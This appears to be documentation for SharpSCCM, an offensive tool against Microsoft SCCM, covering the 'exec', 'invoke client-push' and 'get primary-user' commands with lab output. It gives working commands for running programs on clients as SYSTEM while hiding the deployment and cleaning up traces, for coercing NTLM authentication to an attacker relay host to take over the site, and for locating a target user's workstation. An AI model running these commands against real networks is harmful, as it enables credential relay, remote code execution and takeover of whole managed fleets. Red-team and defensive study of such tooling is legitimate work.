# exec
### Description
Execute an application from a specified UNC path on a client device or collection of client devices in the context of the logged-on user or SYSTEM. This command can also be used to request NTLM authentication from an SCCM client device or device collection to an arbitrary destination.

### Requirements
- SCCM Full Administrator or Application Administrator context

### Example Usage
Execute the program at `<path>` on `<device>` as the logged-on user

 &nbsp; &nbsp;`SharpSCCM.exe <server> <sitecode> exec -d <device> -p <path>`

Execute the program at `<path>` on `<device>` as SYSTEM

 &nbsp; &nbsp;`SharpSCCM.exe <server> <sitecode> exec -d <device> -p <path> -s`

Request NTLM authentication from the logged-on user on `<device>` to `<relay_server_ip>`

 &nbsp; &nbsp;`SharpSCCM.exe <server> <sitecode> invoke client-auth -d <device_name> -r <relay_server_ip>`

Request NTLM authentication from the machine account on `<device>` to `<relay_server_ip>`

 &nbsp; &nbsp;`SharpSCCM.exe <server> <sitecode> invoke client-auth -d <device_name> -r <relay_server_ip@port> -s`

### Example Output
```
PS C:\Users\cave.johnson.APERTURE\SharpSCCM\bin\x64\Release> .\SharpSCCM.exe atlas ps1 exec -d "GLADOS" -r 192.168.57.130
[+] Connecting to \\atlas\root\SMS\site_ps1
[+] Creating new device collection: Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Adding GLADOS to Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Added GLADOS to Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Waiting 15s for collection to populate
[+] Creating new application: Application_e670c053-74ef-49b4-8ef6-5509f41b0729
[+] Updated application to hide it from the Configuration Manager console
[+] Updated application to run in the context of the logged on user
[+] Creating new deployment of Application_e670c053-74ef-49b4-8ef6-5509f41b0729 to Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Found 1 applications named Application_e670c053-74ef-49b4-8ef6-5509f41b0729
[+] Found 1 collections named Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Waiting 30s for new deployment to become available
[+] Forcing all members of Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137 to check for updates and execute any new applications available
[+] Waiting 1m for NTLM authentication
[+] Cleaning up
[+] Found deployment of Application_e670c053-74ef-49b4-8ef6-5509f41b0729 to Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Deleted deployment of Application_e670c053-74ef-49b4-8ef6-5509f41b0729 to Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Found 1 applications named Application_e670c053-74ef-49b4-8ef6-5509f41b0729
[+] Deleted all applications named Application_e670c053-74ef-49b4-8ef6-5509f41b0729
[+] Found 1 collections named Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Deleted all collections named Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Done!
```

# invoke client-push

### Description
Coerce the server to authenticate to an arbitrary destination via NTLM (if enabled) by registering a new device and sending a heartbeat data discovery record (DDR) with the ClientInstalled flag set to false. 

This function can be used to:
- take over an SCCM site by relaying SMB authentication to MSSQL (or SMB, if signing is not required) on the site database server
- take over an SCCM site by relaying HTTP authentication to LDAP on a domain controller where signing or channel binding is not required
- take over SCCM clients by relaying SMB authentication to SMB on clients where signing is not required and installation accounts are members of the local Administrators group

### Requirements
- Medium integrity context (i.e., any user account) on a Windows system with connectivity to an SCCM management point
- Automatic site assignment and site-wide client push installation are enabled
- Fallback to NTLM authentication is not explicitly disabled

### Example Usage

Force the SCCM server to send NTLM authentication to `<target>` via SMB

 &nbsp; &nbsp;`SharpSCCM.exe <server> <sitecode> invoke client-push -t <target>`

Force the SCCM server to send NTLM authentication to `<target>` via HTTP (WebClient must be enabled)

 &nbsp; &nbsp;`SharpSCCM.exe <server> <sitecode> invoke client-push -t <target@port>`

### Example Output
```
PS C:\Users\cave.johnson.APERTURE\SharpSCCM\bin\x64\Release> .\SharpSCCM.exe atlas ps1 invoke client-push -t 192.168.57.130
[+] Discovering local properties for client registration request
[+] Modifying client registration request properties
  ClientFqdn: 192.168.57.130
  NetBiosName: 192.168.57.130
  SiteCode: ps1

[+] Registration Request Body:
<...snip...>
[+] Sending HTTP registration request to atlas:80
[+] Received unique GUID for new device: GUID:19B65F3B-AAD8-41C1-B4BE-E6917FA0B8BE
[+] Discovering local properties for DDR inventory report
[+] Modifying DDR and inventory report properties
[+] Discovered PlatformID: Microsoft Windows NT Server 10.0
[+] Modified PlatformID: Microsoft Windows NT Workstation 2010.0
[+] DDR Body:
<...snip...>
[+] Inventory Report Body:
<...snip...>
[+] Sending DDR from GUID:19B65F3B-AAD8-41C1-B4BE-E6917FA0B8BE to MP_DdrEndpoint endpoint on atlas:ps1 and requesting client installation on 192.168.57.130
```

# get primary-user

### Description
When enabled, automatic User Device Affinity identifies a user’s device(s) as any computer they used for > 48 hours within a 30-day period by default. SCCM admins can also import user devices manually. This command displays the device(s) where a specified user has User Device Affinity (e.g., their workstation).

### Requirements

### Example Usage

Get the list of devices where `<username>` is a primary user

 &nbsp; &nbsp;`SharpSCCM.exe <server> <sitecode> get primary-user -u <username>`

### Example Output
```
.\SharpSCCM.exe atlas ps1 get primary-user -u chell
[+] Connecting to \\atlas\root\SMS\site_ps1
[+] Executing WQL query: SELECT * FROM SMS_UserMachineRelationship WHERE UniqueUserName LIKE '%chell%'
-----------------------------------
SMS_UserMachineRelationship
-----------------------------------
CreationTime: 20220528005101.523000+000
IsActive: True
RelationshipResourceID: 25165825
ResourceClientType: 1
ResourceID: 16777227
ResourceName: GLADOS
Sources: 2
Types: 1
UniqueUserName: aperture\chell
-----------------------------------
```
